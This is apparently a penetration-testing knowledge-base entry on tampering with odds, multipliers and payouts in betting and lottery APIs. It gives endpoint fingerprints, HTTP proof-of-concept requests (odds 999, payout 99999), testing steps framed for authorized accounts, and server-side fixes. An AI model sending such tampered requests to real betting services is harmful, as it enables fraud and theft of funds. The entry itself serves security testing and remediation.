---
title: Betting/Settlement Odds and Multiplier Tampering (Funds)
cve: None (business logic)
severity: critical
cvss: 9.0
product: Betting/lottery bet endpoints
versions: Any
ports: 80, 443
keywords: bet, odds, odds, multiplier, settlement, tampering
entry: Modify odds/multiple in the bet body
verified: false
sources: Compiled from public sources (business logic category, no CVE)
---

## Fingerprint

```
/api/bet/create    {"odds":1.98,"amount":100,"issue":"2024110"}
/api/bet/settle    /api/lottery/bet   /api/game/bet
```

Odds/multipliers should be computed server-side based on the play type. If `odds`, `multiple`, `rate`, or `payout` appear in the request body, that is a tamperable point.

## Prerequisites

- An authorized test account (small balance); ability to capture bet requests.

## PoC

```http
### 1) Tamper with odds
POST /api/bet/create HTTP/1.1
Content-Type: application/json

{"issue":"2024110","amount":10,"odds":999,"selection":"home"}

### 2) Tamper with multiplier/settlement amount
POST /api/bet/settle HTTP/1.1

{"betId":123,"payout":99999}
```

## Exploitation Steps

1. Place a normal bet with the minimum amount and record the `odds` and `payout` returned by the server (baseline).
2. Increase `odds` and place another bet: if the `payout` in the response is calculated using the requested odds ⇒ hit.
3. Try the settlement endpoint by modifying `payout`/`amount`/`status`; only do this on your own bet slips.
4. Try negative/zero values (`amount:-10`) and oversized multipliers (`multiple:100`) to test server-side validation.
5. Verdict: it only counts if **both the bet response and the post-settlement balance** change according to the tampered values; keep the bet slip ID as evidence.

## Fixes and Mitigations

- Odds/multipliers/settlement must always be computed server-side based on the play type and issue number; the request body should only accept `issue`+`selection`+`amount`.
- Enforce upper/lower bound validation on amounts and odds; make settlement idempotent (unique bet slip state machine).
- Reconciliation: after each draw, verify that bet slip odds match the system odds.

## References

- OWASP WSTG-BUSL-01; CWE-472.
